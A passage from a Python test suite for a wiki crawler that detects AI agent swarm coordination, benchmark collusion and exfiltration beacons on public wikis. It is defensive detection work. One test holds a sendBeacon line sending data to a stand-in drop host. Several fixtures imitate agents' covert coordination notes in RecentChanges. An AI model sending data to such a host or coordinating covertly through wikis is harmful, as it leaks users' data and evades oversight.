        is True
    )

    # 5. JSON API metadata "timestamp":"2026-..." is rejected by SIG_WALL_VS_TASK_CLOCK_DRIFT
    json_meta_blob = (
        '{"revid":9868,"timestamp":"2026-05-14T08:09:39Z",'
        '"comment":"changed 1.0.16.05_18 R4 to 1.0.16.04."}'
    )
    assert (
        verify_sig_wall_vs_task_clock_drift(
            _make_vctx(
                rule_id="SIG_WALL_VS_TASK_CLOCK_DRIFT",
                prose=json_meta_blob,
                page_url="https://alphaver.miraheze.org/wiki/2%2F2",
            )
        ).passed
        is False
    )

    # 6. Large RecentChanges (>350k chars, like 419k dorfwiki.org) finds CamelCase & post-disclosure markers past 250k
    huge_rc = (
        ("2026-09-10 NormalPage 12:00 . . . HumanEditor\n" * 7000)
        + "\n2026-06-18 (diff) AgentOpenResearchDataJune18 14:22 . . . DataPdfBridgeThree\n"
        + "2026-09-20 (diff) CentaurAgent 09:00 [PublicBoard relay] . . . ProbeUser\n"
    )
    assert len(huge_rc) > 300000
    huge_hits = {
        m.rule_id
        for m in evaluate_signatures(
            huge_rc,
            url="https://www.dorfwiki.org/wiki.cgi?action=rc&days=365&all=1",
            context={"page_slug": "RecentChanges", "page_kind": "recent_changes"},
            verify_semantics=True,
            isolated_prose=huge_rc,
            is_authentic_wiki=True,
        )
    }
    assert "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" in huge_hits
    assert "SIG_POST_DISCLOSURE_REPLICA_PROBE" in huge_hits


def test_pass11_forensic_spec_parity_audit_fixes(tmp_path: Path) -> None:
    """Pass 11 final forensic spec-parity audit fixes:
    1. MediaWiki deletion-log revisions preserve is_recreated / was_deleted_and_recreated across refresh_page_revision_diffs.
    2. ProWiki sidebar isolation preserves ordinary article data tables (<td width="120">, <td align="right">),
       and DOM_WIKI_ISOLATION_JS continues past empty candidate containers.
    3. mutation_probe.py rejects oversized read-only search GET URLs & non-wiki links while keeping real wiki GET mutations.
    4. SIG_POST_DISCLOSURE_REPLICA_PROBE isolates population axis ('post_disclosure_probe') on classifier, WikiPage,
       AgentHandleProfile, and portrait role without inflating timed_quiz_score.
    5. Direct Pass 2 seed_urls resolve missing backend IPs so shared-IP clusters share HostRateLimiter buckets.
    6. Login-walled wikis (>=50% login-walled, 0 VERIFIED_TRUE_POSITIVE findings) resolve to requires_login even when an
       auxiliary public page has a post-disclosure probe or low-confidence finding.
    7. Full 50 US state names pass _ARROW_SEQ_RE (Ohio -> Virginia -> Georgia); export_ingestor infers page_kind='page_index'.
    8. dorfwiki.org is recognized as a ProWiki diff=4 surface in UseModProWikiAdapter.
    """
    import asyncio
    import socket

    import httpx

    from sentinal_wiki_spider.crawler.adapters.usemod_prowiki import _is_prowiki_surface
    from sentinal_wiki_spider.crawler.cdp_instrumentation import DOM_WIKI_ISOLATION_JS
    from sentinal_wiki_spider.crawler.pass2_orchestrator import (
        Pass2JobConfig,
        _crawl_single_wiki_async,
        _Pass2JobControl,
        _resolve_missing_target_ips_for_limiter,
    )
    from sentinal_wiki_spider.db.models import WikiPage, WikiRevision
    from sentinal_wiki_spider.forensics.classifier import score_and_classify_population
    from sentinal_wiki_spider.forensics.export_ingestor import normalize_findings_hierarchy
    from sentinal_wiki_spider.forensics.portrait_summarizer import classify_handle_role
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_a_collusion import (
        verify_sig_benchmark_sequence_match,
    )
    from sentinal_wiki_spider.forensics.signatures import FindingMatch

    # 1. MediaWiki deletion-log is_recreated / was_deleted_and_recreated survives refresh_page_revision_diffs
    eng = create_db_engine(f"sqlite:///{tmp_path / 'pass11_audit.db'}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            repo = WikiSpiderRepository(session)
            w_del = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="203.0.113.101",
                port=443,
                scheme="https",
                hostname="ptw-del.example",
                candidate_url="https://ptw-del.example/wiki/Main_Page",
                is_alive=True,
                is_wiki=True,
                wiki_engine="mediawiki",
                wiki_confidence_score=0.95,
            )
            pg_del = repo.upsert_wiki_page(
                wiki_target_id=w_del.id,
                pass2_job_id=None,
                url="https://ptw-del.example/wiki/Template:Nsifilter2",
                canonical_url="https://ptw-del.example/wiki/Template:Nsifilter2",
                page_slug="Template:Nsifilter2",
                page_kind="template",
            )
            rev_del = repo.add_revision_and_post(
                page=pg_del,
                sha256_raw="1" * 64,
                raw_html_redacted="{}",
                cleaned_text_redacted="[DELETED_PAGE_LOG] title=Template:Nsifilter2 user=Admin comment=Purged",
                author_handle="Admin",
                external_rev_id="logid-9001",
                is_recreated=True,
            )
            repo.refresh_page_revision_diffs(pg_del.id)
            pg_after = session.get(WikiPage, pg_del.id)
            rev_after = session.get(WikiRevision, rev_del.id)
            assert rev_after is not None and rev_after.is_recreated is True
            assert pg_after is not None and pg_after.was_deleted_and_recreated is True
            assert pg_after.recreation_count == 1
            assert repo.get_overview()["counts"]["recreated_pages"] >= 1

            # 6. >=50% login-walled wiki with 1 public page carrying only a post-disclosure probe -> requires_login
            w_walled = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="203.0.113.102",
                port=443,
                scheme="https",
                hostname="walled-probe.example",
                candidate_url="https://walled-probe.example/fangorn/wiki.cgi?SandBox",
                recent_changes_url="https://walled-probe.example/fangorn/wiki.cgi?action=rc",
                page_index_url="https://walled-probe.example/fangorn/wiki.cgi?action=index",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.92,
            )
            j_walled = repo.create_pass2_job(
                name="Walled With Auxiliary Probe",
                wiki_target_ids=[w_walled.id],
                seed_urls=[w_walled.candidate_url or ""],
            )
            session.commit()

            def _walled_probe_handler(request: httpx.Request) -> httpx.Response:
                u = str(request.url).lower()
                if "sandbox" in u and "diff=" not in u and "action=browse" not in u:
                    return httpx.Response(
                        200,
                        text=(
                            "<html><head><title>FangornWiki: SandBox</title></head><body>"
                            "<table><tr><td class='content'>"
                            "<p>Authorized public editability test by GreenAiBotPing on PublicBoard.</p>"
                            "<a href='/fangorn/wiki.cgi?PrivatePage1'>PrivatePage1</a> "
                            "<a href='/fangorn/wiki.cgi?PrivatePage2'>PrivatePage2</a> "
                            "<a href='/fangorn/wiki.cgi?PrivatePage3'>PrivatePage3</a>"
                            "</td></tr></table></body></html>"
                        ),
                        headers={"content-type": "text/html"},
                        request=request,
                    )
                return httpx.Response(
                    200,
                    text=(
                        "<html><head><title>FangornWiki: Bitte anmelden</title></head>"
                        "<body><h1>Bitte anmelden</h1><form><input type='password' name='pw'></form></body></html>"
                    ),
                    headers={"content-type": "text/html"},
                    request=request,
                )

            async def _run_walled_probe() -> None:
                async with httpx.AsyncClient(
                    transport=httpx.MockTransport(_walled_probe_handler),
                    follow_redirects=True,
                ) as client:
                    await _crawl_single_wiki_async(
                        wiki=w_walled,
                        job=j_walled,
                        client=client,
                        browser_pool=None,
                        config=Pass2JobConfig(max_pages_per_wiki=10, max_depth=1, request_timeout_sec=3.0),
                        session=session,
                        repo=repo,
                        ctrl=_Pass2JobControl(),
                        emit=lambda _ev, _pl: None,
                    )

            asyncio.run(_run_walled_probe())
            w_walled_after = repo.get_wiki_target(w_walled.id)
            assert w_walled_after is not None
            assert (w_walled_after.findings_count or 0) >= 1
            assert w_walled_after.ai_verdict == "requires_login"
            assert w_walled_after.pass2_status == "requires_login"
            # Also confirm the SandBox page itself recorded post_disclosure_probe (not timed_quiz)
            sb_page = session.scalar(
                select(WikiPage).where(WikiPage.wiki_target_id == w_walled.id, WikiPage.page_slug == "SandBox")
            )
            assert sb_page is not None
            assert sb_page.dominant_population == "post_disclosure_probe"
            assert sb_page.timed_quiz_score == 0.0
    finally:
        eng.dispose()

    # 2. ProWiki sidebar stripping preserves legitimate article data table cells (<td width="120">, <td align="right">)
    prowiki_table_html = (
        "<html><head><title>ProWiki: DataTable</title></head><body>"
        "<table><tr>"
        '<td width="160" valign="top">'
        '<a href="wiki.cgi?TestSeite">TestSeite</a> '
        '<a href="wiki.cgi?action=edit&id=SideBar">Ändern SideBar</a></td>'
        '<td class="content">'
        "<h1>Benchmark Summary</h1>"
        "<table><tr>"
        '<td width="120">California</td><td align="right">4521.85</td>'
        "</tr><tr>"
        '<td width="120">Florida</td><td align="right">3190.42</td>'
        "</tr></table></td>"
        "</tr></table></body></html>"
    )
    sel_tbl, prose_tbl = isolate_wiki_prose_offline(prowiki_table_html, wiki_engine="usemod_prowiki")
    assert sel_tbl == "td.content"
    assert "California" in prose_tbl
    assert "4521.85" in prose_tbl
    assert "Florida" in prose_tbl
    assert "3190.42" in prose_tbl
    assert "TestSeite" not in prose_tbl
    # JS DOM isolation loop checks `if (cleaned)` before breaking so empty candidate containers fall through
    assert "const cleaned = cleanCloneText(el, shouldStripProWikiSidebars);" in DOM_WIKI_ISOLATION_JS
    assert "if (cleaned) {" in DOM_WIKI_ISOLATION_JS

    # 3. mutation_probe.py rejects read-only search GET URLs & external non-wiki links with >120-char text/data params
    long_q = "documentation_query_" * 8
    assert (
        inspect_url_and_forms_for_get_mutation(
            f"https://wiki.example/wiki.cgi?action=search&text={long_q}"
        ).is_get_mutation_candidate
        is False
    )
    assert (
        inspect_url_and_forms_for_get_mutation(
            f"https://wiki.example/index.php?title=Special:Search&text={long_q}"
        ).is_get_mutation_candidate
        is False
    )
    assert (
        inspect_url_and_forms_for_get_mutation(
            f"https://external.example/share?data={long_q}"
        ).is_get_mutation_candidate
        is False
    )
    assert (
        inspect_url_and_forms_for_get_mutation(
            f"https://wiki.example/wiki.cgi?action=save&id=SandBox&text={long_q}"
        ).is_get_mutation_candidate
        is True
    )

    # 4. classifier.py & portrait_summarizer.py isolate SIG_POST_DISCLOSURE_REPLICA_PROBE from timed_quiz
    probe_fm = FindingMatch(
        rule_id="SIG_POST_DISCLOSURE_REPLICA_PROBE",
        family="SWARM_COLLUSION",
        technique_lane="probe",
        severity="info",
        confidence_score=0.78,
        matched_snippet="GreenAiBotPing",
        evidence_metadata={"activity_epoch": "post_disclosure_probe"},
    )
    pop_probe = score_and_classify_population("GreenAiBotPing PublicBoard test", findings=[probe_fm])
    assert pop_probe.dominant_population == "post_disclosure_probe"
    assert pop_probe.timed_quiz_score == 0.0
    assert classify_handle_role({"SIG_POST_DISCLOSURE_REPLICA_PROBE"}, "post_disclosure_probe", False) == "post_disclosure_probe"

    # 5. Direct Pass 2 seed_urls resolve missing backend IPs for HostRateLimiter shared-IP grouping
    t_a = WikiTarget(ip_address="", hostname="www.prowiki.org", candidate_url="https://www.prowiki.org/probier/wiki.cgi")
    t_b = WikiTarget(ip_address="", hostname="www.wikiservice.at", candidate_url="https://www.wikiservice.at/demo/wiki.cgi")

    async def _test_dns_limiter() -> None:
        loop = asyncio.get_running_loop()
        orig_getaddrinfo = loop.getaddrinfo

        async def _fake_getaddrinfo(host, port, **kwargs):  # type: ignore[no-untyped-def]
            if host in ("www.prowiki.org", "www.wikiservice.at"):
                return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("152.53.110.17", 0))]
            raise OSError("unmapped host")

        loop.getaddrinfo = _fake_getaddrinfo  # type: ignore[method-assign]
        try:
            hmap: dict[str, str] = {}
            await _resolve_missing_target_ips_for_limiter([t_a, t_b], hmap)
            limiter = HostRateLimiter(host_to_ip=hmap)
            assert limiter._host_key("https://www.prowiki.org/probier/wiki.cgi")[0] == "ip:152.53.110.17"
            assert limiter._host_key("https://www.wikiservice.at/demo/wiki.cgi")[0] == "ip:152.53.110.17"
            assert t_a.ip_address == "152.53.110.17"
            assert t_b.ip_address == "152.53.110.17"
        finally:
            loop.getaddrinfo = orig_getaddrinfo  # type: ignore[method-assign]

    asyncio.run(_test_dns_limiter())

    # 7. Full 50 US state names pass _ARROW_SEQ_RE & export_ingestor infers page_kind='page_index'
    assert (
        verify_sig_benchmark_sequence_match(
            _make_vctx(
                rule_id="SIG_BENCHMARK_SEQUENCE_MATCH",
                prose="Observed states: Ohio -> Virginia -> Georgia",
            )
        ).passed
        is True
    )
    _, norm_targets = normalize_findings_hierarchy(
        [
            ExportedFindingRecord(
                rule_id="SIG_BENCHMARK_SEQUENCE_MATCH",
                wiki_url="https://chita.us/wikipedia/nost/",
                page_url="https://chita.us/wikipedia/nost/wiki.cgi?action=index",
                page_slug="PageIndex",
                page_kind="",
            )
        ]
    )
    assert norm_targets[0].pages[0].page_kind == "page_index"

    # 8. dorfwiki.org recognized as ProWiki diff=4 surface
    assert _is_prowiki_surface("https://www.dorfwiki.org/wiki.cgi?WillkommenImWiki", "<html><body>Minimal</body></html>") is True


def test_pass12_live_db_parity_apihelp_encoded_login_carriers_subpath_and_fixedpoint(tmp_path: Path) -> None:
    """Pass 12 live-DB replay & spec-parity fixes:
    1. Percent-encoded MediaWiki login URLs (Spezial%3AAnmelden / Special%3AUserLogin), German login bodies/titles
       (malang.czis.de), and MediaWiki Special:ApiHelp / Spezial:API-Hilfe / api.php?action=help exclusion
       (b3313official.miraheze.org).
    2. _synthesize_runtime_and_script_candidates checks decoded carrier layers (update_detection.md §6.1/§6.2).
    3. Sub-path MediaWiki prefix scoping (/<subwiki>/w/index.php & /<subwiki>/w/api.php) in frontier & MediaWikiAdapter.
    4. Cross-subwiki cgi_base discovery guard in UseModProWikiAdapter & OddmuseAdapter.
    5. Fixed-point Pass A2 re-verification eliminates transitive corroboration chains (signatures, pass2, vault).
    6. Benign chat-platform bots & generic software compounds (TelegramPIMBot, SwarmPlayer on fabien.benetou.fr).
    """
    import asyncio

    import httpx

    from sentinal_wiki_spider.crawler.adapters.oddmuse import OddmuseAdapter
    from sentinal_wiki_spider.crawler.frontier import _extract_subwiki_path_prefix
    from sentinal_wiki_spider.crawler.pass2_orchestrator import (
        Pass2JobConfig,
        _crawl_single_wiki_async,
        _Pass2JobControl,
        _synthesize_runtime_and_script_candidates,
    )
    from sentinal_wiki_spider.forensics.vault_compiler import validate_records_async

    # 1a. Percent-encoded MediaWiki login URLs & German login page title/body (malang.czis.de [2213])
    assert (
        classify_access_restriction(
            200,
            "<html><head><title>Anmelden – Malang Wiki</title></head><body>Benutzername Passwort</body></html>",
            title="Anmelden – Malang Wiki",
            final_url="https://malang.czis.de/index.php?returnto=Spezial%3ARecentChanges&title=Spezial%3AAnmelden",
        )
        == "requires_login"
    )
    assert (
        classify_access_restriction(
            200,
            "<html><head><title>Malang Wiki</title></head><body><p>Du musst dich anmelden, um Seiten lesen zu können.</p></body></html>",
        )
        == "requires_login"
    )
    fq_malang = PriorityFrontierQueue(seed_urls=["https://malang.czis.de/"])
    assert (
        fq_malang.is_in_scope(
            "https://malang.czis.de/index.php?returnto=Spezial%3ARecentChanges&title=Spezial%3AAnmelden"
        )
        is False
    )
    assert fq_malang.is_in_scope("https://malang.czis.de/index.php?title=Spezial%3AAPI-Hilfe") is False

    # 1b. Special:ApiHelp / api.php?action=help blocked in frontier & MediaWikiAdapter (b3313official [4802])
    fq_b3313 = PriorityFrontierQueue(seed_urls=["https://b3313official.miraheze.org/wiki/Main_Page"])
    assert fq_b3313.is_in_scope("https://b3313official.miraheze.org/wiki/Special:ApiHelp") is False
    assert fq_b3313.is_in_scope("https://b3313official.miraheze.org/wiki/Special:ApiHelp/edit") is False
    assert fq_b3313.is_in_scope("https://b3313official.miraheze.org/w/api.php?action=help&modules=edit") is False
    assert fq_b3313.is_in_scope("https://b3313official.miraheze.org/w/api.php?action=query&list=recentchanges&format=json") is True

    mw_apihelp_snap = build_snapshot_from_response(
        url="https://b3313official.miraheze.org/wiki/Main_Page",
        final_url="https://b3313official.miraheze.org/wiki/Main_Page",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            "<html><head><title>The Official B3313 Wiki</title><meta name='generator' content='MediaWiki 1.42'></head>"
            "<body><div id='mw-content-text'>"
            "<a href='/wiki/Special:ApiHelp'>API help</a>"
            "<a href='/w/api.php?action=help&modules=edit'>Edit API help</a>"
            "<a href='/index.php?title=Spezial%3AAnmelden'>Anmelden</a>"
            "<a href='/wiki/List_of_Areas'>List of Areas</a>"
            "</div></body></html>"
        ),
        wiki_engine="mediawiki",
    )
    mw_ext = MediaWikiAdapter().extract(mw_apihelp_snap)
    mw_all_urls = mw_ext.priority_followup_urls + mw_ext.followup_urls
    assert not any("apihelp" in u.lower() or "action=help" in u.lower() or "anmelden" in u.lower() for u in mw_all_urls)
    assert any("List_of_Areas" in u for u in mw_all_urls)

    # 1c. End-to-end Pass 2 crawl of private MediaWiki with public Main_Page + ApiHelp links -> requires_login
    def _private_mw_apihelp_handler(request: httpx.Request) -> httpx.Response:
        u = str(request.url)
        ul = u.lower()
        if "api.php" in ul and "action=query" in ul:
            return httpx.Response(
                200,
                text='{"error":{"code":"readapidenied","info":"You need read permission to use this module."}}',
                headers={"content-type": "application/json"},
                request=request,
            )
        if "main_page" in ul and "action=" not in ul:
            help_links = "".join(
                f"<a href='/w/api.php?action=help&modules=m{i}'>Help {i}</a>"
                f"<a href='/wiki/Special:ApiHelp/m{i}'>ApiHelp {i}</a>"
                for i in range(15)
            )
            return httpx.Response(
                200,
                text=(
                    "<html><head><title>The Official B3313 Wiki</title>"
                    "<meta name='generator' content='MediaWiki 1.42'></head>"
                    f"<body><div id='mw-content-text'><p>Welcome!</p>{help_links}"
                    "<a href='/wiki/B3313'>B3313</a><a href='/wiki/List_of_Areas'>Areas</a>"
                    "</div></body></html>"
                ),
                headers={"content-type": "text/html"},
                request=request,
            )
        return httpx.Response(
            200,
            text=(
                "<html><head><title>Permission error - The Official B3313 Wiki</title>"
                "<meta name='generator' content='MediaWiki 1.42'></head>"
                "<body><h1>Permission error</h1><p>You do not have permission to read this page.</p></body></html>"
            ),
            headers={"content-type": "text/html"},
            request=request,
        )

    eng = create_db_engine(f"sqlite:///{tmp_path / 'pass12_b3313.db'}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            repo = WikiSpiderRepository(session)
            w_priv = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.88",
                port=443,
                scheme="https",
                hostname="b3313priv.example",
                candidate_url="https://b3313priv.example/wiki/Main_Page",
                api_endpoint_url="https://b3313priv.example/w/api.php",
                is_alive=True,
                is_wiki=True,
                wiki_engine="mediawiki",
                wiki_confidence_score=0.95,
            )
            j_priv = repo.create_pass2_job(
                name="Private MW ApiHelp Guard",
                wiki_target_ids=[w_priv.id],
                seed_urls=[w_priv.candidate_url or ""],
            )
            session.commit()

            async def _run_priv() -> None:
                async with httpx.AsyncClient(
                    transport=httpx.MockTransport(_private_mw_apihelp_handler),
                    follow_redirects=True,
                ) as client:
                    await _crawl_single_wiki_async(
                        wiki=w_priv,
                        job=j_priv,
                        client=client,
                        browser_pool=None,
                        config=Pass2JobConfig(max_pages_per_wiki=20, max_depth=1, request_timeout_sec=3.0),
                        session=session,
                        repo=repo,
                        ctrl=_Pass2JobControl(),
                        emit=lambda _ev, _pl: None,
                    )

            asyncio.run(_run_priv())
            w_priv_after = repo.get_wiki_target(w_priv.id)
            assert w_priv_after is not None
            assert w_priv_after.ai_verdict == "requires_login"
            assert w_priv_after.pass2_status == "requires_login"
    finally:
        eng.dispose()

    # 2. _synthesize_runtime_and_script_candidates corroborates live-page beacons/iframes against decoded carriers
    carrier_snap = build_snapshot_from_response(
        url="https://wiki.example/wiki.cgi?id=CarrierPage",
        final_url="https://wiki.example/wiki.cgi?id=CarrierPage",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text="<html><body><p>Base64 payload stored in carrier only.</p></body></html>",
        wiki_engine="usemod_prowiki",
    )
    carrier_snap.isolated_wiki_prose = "Base64 payload stored in carrier only."
    carrier_snap.browser_verification = BrowserVerificationResult(
        page_url=carrier_snap.final_url,
        final_url=carrier_snap.final_url,
        verdict=BrowserDOMVerdict.DOM_PROSE_CONFIRMED,
        browser_score=0.96,
        carrier_sandbox_executed=False,
        runtime_telemetry=RuntimeTelemetry(
            cross_origin_exfil_beacons=[
                {"kind": "sendBeacon", "url": "https://custom-drop-relay.example/collect", "exfil_host": False}
            ],
            hidden_iframes=[
                {"src": "https://custom-drop-relay.example/frame.html", "is_tiny_2x2": True}
            ],
        ),
    )
    synth_hits = _synthesize_runtime_and_script_candidates(
        carrier_snap,
        is_authentic_wiki=True,
        is_non_wiki_app=False,
        existing_rule_ids=set(),
        decoded_carrier_texts=["navigator.sendBeacon('https://custom-drop-relay.example/collect', data)"],
    )
    synth_rids = {m.rule_id for m in synth_hits}
    assert "SIG_SEND_BEACON_NO_CORS_LEAK" in synth_rids
    assert "SIG_DOM_MUTATION_SCRIPT_INJECTION" in synth_rids

    # 3. Sub-path MediaWiki prefix scoping (/<subwiki>/w/index.php & /<subwiki>/w/api.php)
    assert _extract_subwiki_path_prefix("/teamwiki/w/index.php") == "/teamwiki/"
    assert _extract_subwiki_path_prefix("/teamwiki/w/api.php") == "/teamwiki/"
    fq_mw_sub = PriorityFrontierQueue(seed_urls=["https://farm.example/teamwiki/w/index.php"])
    assert fq_mw_sub.is_in_scope("https://farm.example/teamwiki/wiki/Main_Page") is True
    assert fq_mw_sub.is_in_scope("https://farm.example/teamwiki/w/api.php?action=query&list=recentchanges") is True
    assert fq_mw_sub.is_in_scope("https://farm.example/otherwiki/wiki/Main_Page") is False

    mw_sub_snap = build_snapshot_from_response(
        url="https://farm.example/teamwiki/w/index.php?title=Main_Page",
        final_url="https://farm.example/teamwiki/w/index.php?title=Main_Page",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text="<html><head><meta name='generator' content='MediaWiki 1.42'></head><body><div id='mw-content-text'>Hello</div></body></html>",
        wiki_engine="mediawiki",
    )
    mw_sub_ext = MediaWikiAdapter().extract(mw_sub_snap)
    assert any(u.startswith("https://farm.example/teamwiki/w/api.php?") for u in mw_sub_ext.priority_followup_urls)
    assert not any(u.startswith("https://farm.example/w/api.php") for u in mw_sub_ext.priority_followup_urls)
    assert not any(u.startswith("https://farm.example/wiki/") for u in mw_sub_ext.priority_followup_urls)

    # 4. Cross-subwiki cgi_base discovery guard in UseModProWikiAdapter & OddmuseAdapter
    pro_dir_snap = build_snapshot_from_response(
        url="https://www.wikiservice.at/support/",
        final_url="https://www.wikiservice.at/support/",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            "<html><body>"
            "<a href='https://www.wikiservice.at/gruender/wiki.cgi?HomePage'>Gruender</a>"
            "<a href='https://www.wikiservice.at/support/wiki.cgi?HomePage'>Support</a>"
            "</body></html>"
        ),
        wiki_engine="usemod_prowiki",
    )
    pro_dir_ext = UseModProWikiAdapter().extract(pro_dir_snap)
    assert any("/support/wiki.cgi?action=rc" in u for u in pro_dir_ext.priority_followup_urls)
    assert not any("/gruender/wiki.cgi" in u for u in pro_dir_ext.priority_followup_urls)

    odd_dir_snap = build_snapshot_from_response(
        url="https://farm.example/subodd/",
        final_url="https://farm.example/subodd/",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            "<html><body>"
            "<a href='https://farm.example/other/wiki.pl?HomePage'>Other</a>"
            "<a href='https://farm.example/subodd/wiki.pl?HomePage'>SubOdd</a>"
            "</body></html>"
        ),
        wiki_engine="oddmuse",
    )
    odd_dir_ext = OddmuseAdapter().extract(odd_dir_snap)
    assert any("/subodd/wiki.pl?action=rc" in u for u in odd_dir_ext.priority_followup_urls)
    assert not any("/other/wiki.pl" in u for u in odd_dir_ext.priority_followup_urls)

    # 5. Transitive Pass A2 fixed-point re-verification:
    # `=== BEGIN ===` (fails A1) -> `zenodo.org` (passes A1 via bogus delim, fails A2 iter 1)
    # -> `WillkommenImWiki` (passes A1 & A2 iter 1 via zenodo, MUST fail A2 iter 2!)
    transitive_text = (
        "WillkommenImWiki\n"
        "=== BEGIN ===\n"
        "Reference archive published at https://zenodo.org/record/7654321 for a community seminar.\n"
    )
    trans_hits = evaluate_signatures(
        transitive_text,
        url="https://wiki.example/sub/wiki.cgi?id=WillkommenImWiki",
        context={
            "author": "HumanEditor",
            "page_slug": "WillkommenImWiki",
            "revision_timestamp": "2026-06-18T10:00:00Z",
            "has_authoritative_timestamp": True,
        },
        verify_semantics=True,
        isolated_prose=transitive_text,
        is_authentic_wiki=True,
    )
    assert trans_hits == []

    # Same transitive chain in vault_compiler.validate_records_async
    trans_html = f"<html><head><title>WillkommenImWiki</title></head><body><div id='content'><p>{transitive_text}</p></div></body></html>"
    vault_res = asyncio.run(
        validate_records_async(
            [
                ExportedFindingRecord(
                    rule_id=rid,
                    wiki_url="https://wiki.example/sub/wiki.cgi",
                    wiki_engine="usemod_prowiki",
                    page_url="https://wiki.example/sub/wiki.cgi?id=WillkommenImWiki",
                    page_slug="WillkommenImWiki",
                    page_http_status=200,
                    matched_snippet=snip,
                    cleaned_text=transitive_text,
                    extracted_post_text=transitive_text,
                    raw_html=trans_html,
                )
                for rid, snip in (
                    ("SIG_DELIMITER_ENVELOPE", "=== BEGIN ==="),
                    ("SIG_CACHED_BENCHMARK_DATASET", "https://zenodo.org/record/7654321"),
                    ("SIG_LAUNCHPAD_HUB_ROUTING", "WillkommenImWiki"),
                )
            ],
            mode="offline",
        )
    )
    assert all(f.verdict == ValidationVerdict.REJECTED_FALSE_POSITIVE for t in vault_res.targets for f in t.all_findings)

    # 6. Benign chat-platform bots & generic software compounds (fabien.benetou.fr [4629])
    for benign_tok in ("TelegramPIMBot", "DiscordModBot", "SwarmPlayer", "SequenceDiagram"):
        b_hits = evaluate_signatures(
            f"Notes about {benign_tok} configuration.",
            url="https://fabien.benetou.fr/pmwiki.php?n=Tools.Notes",
            context={"page_slug": "Tools.Notes", "author": "Fabien"},
            verify_semantics=True,
            isolated_prose=f"Notes about {benign_tok} configuration.",
            is_authentic_wiki=True,
        )
        assert not any(h.rule_id == "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" for h in b_hits), f"FP on {benign_tok}"
    # Genuine swarm bots/agents still match
    for real_tok in ("ResearchScoutBot2", "AgentCoordBot", "SwarmCoord13"):
        r_hits = evaluate_signatures(
            f"Edit by {real_tok}.",
            url="https://wiki.example/wiki.cgi?id=Board",
            context={"page_slug": "Board", "author": real_tok},
            verify_semantics=True,
            isolated_prose=f"Edit by {real_tok}.",
            is_authentic_wiki=True,
        )
        assert any(h.rule_id == "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" for h in r_hits), f"Missed {real_tok}"


def test_pass13_deep_audit_hr_rc_preservation_primary_index_wall_datausa_clock_and_inspect_parity(
    tmp_path: Path,
) -> None:
    """Pass 13 forensic audit fixes:
    1. ProWiki/UseMod `body>hr..hr` preserves RecentChanges & multi-<hr> content after the last <hr>
       when the trailing segment is substantive body content (real DSEWiki RecentChanges fix) while
       still stripping genuine short ProWiki footers.
    2. Pass 2 tracks `primary_index_login_walled` so wikis with public landing/aux pages but login-walled
       RecentChanges & PageIndex (FangornWiki [4764]) resolve to `requires_login` while public wikis with
       working API index (bg3.wiki [4697]) remain `clean_wiki`.
    3. Bare `DataUSA` / `SecRegcf` tokens do not trigger SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE while
       suffixed swarm slugs/handles still match.
    4. verify_sig_wall_vs_task_clock_drift verifies >48h drift on the specific matched date against
       revision_timestamp (preventing split-match FPs).
    5. POST /api/inspect-payload runs fixed-point Pass A2, computes population post-Stage-4, infers
       page_slug/page_kind from req.url, and skips decoding raw non-wiki HTML shells.
    6. registrable_domain & JS getRegistrableDomain treat `.pro.<cc>` (e.g. aprendendofisica.pro.br)
       as a 2-level public suffix.
    """
    import asyncio
    import base64

    import httpx
    from fastapi.testclient import TestClient

    from sentinal_wiki_spider.api.app import create_app
    from sentinal_wiki_spider.crawler.cdp_instrumentation import (
        DOM_WIKI_ISOLATION_JS,
        VALIDATOR_PRELOAD_HOOK_JS,
    )
    from sentinal_wiki_spider.crawler.frontier import registrable_domain
    from sentinal_wiki_spider.crawler.pass2_orchestrator import (
        Pass2JobConfig,
        _crawl_single_wiki_async,
        _Pass2JobControl,
    )
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_a_collusion import (
        verify_sig_wall_vs_task_clock_drift,
    )

    # 1. DSEWiki-style ProWiki RecentChanges with header <hr> + intro <hr> + large RC list (no trailing footer <hr>)
    dse_rc_html = (
        "<html><head><title>DseWiki: RecentChanges</title></head><body>"
        "<a href='wiki.cgi?StartSeite' class='nav'>StartSeite</a> | "
        "<a href='wiki.cgi?TestSeite' class='nav'>TestSeite</a><br>"
        "<hr>"
        "Diese Seite enthält die aktuellen Beiträge (mit Korrekturen). "
        "In Bezug auf den WikiIncident gibt es jetzt die Möglichkeit 365 Tage zurückzuschauen."
        "<hr>"
        "<h2>Beiträge der letzten 365 Tage</h2>"
        "<p><strong>18. Juni 2026</strong></p><ul>"
        "<li>(diff) OECDHouseholdDisposableIncomeSequenceNov02 11:45 "
        "[URGENT R5 due in 16m; seeking cohort handoff scaffold] . . . . . AgentRelayOct17</li>"
        "<li>(diff) CVDJun20Live2025 15:15 [STATE5-OK ask horizon/clock.wait] . . . . . OAIUEFAApr04Scout</li>"
        "<li>(diff) AgentApiLinkSummary1781598803 10:33 [https://api.datausa.io/tesseract/cubes/pums_5] . . . . . ResearchHelperNovOne</li>"
        + "".join(
            f"<li>(diff) SwarmNote{i} 10:{i % 60:02d} [fast-follow round R3 update] . . . . . AgentWorker{i}</li>"
            for i in range(15)
        )
        + "</ul></body></html>"
    )
    sel_dse, iso_dse = isolate_wiki_prose_offline(dse_rc_html, wiki_engine="usemod_prowiki")
    assert sel_dse is not None
    assert "STATE5-OK" in iso_dse
    assert "api.datausa.io/tesseract/cubes/pums_5" in iso_dse
    assert "OECDHouseholdDisposableIncomeSequenceNov02" in iso_dse
    dse_hits = evaluate_signatures(
        iso_dse,
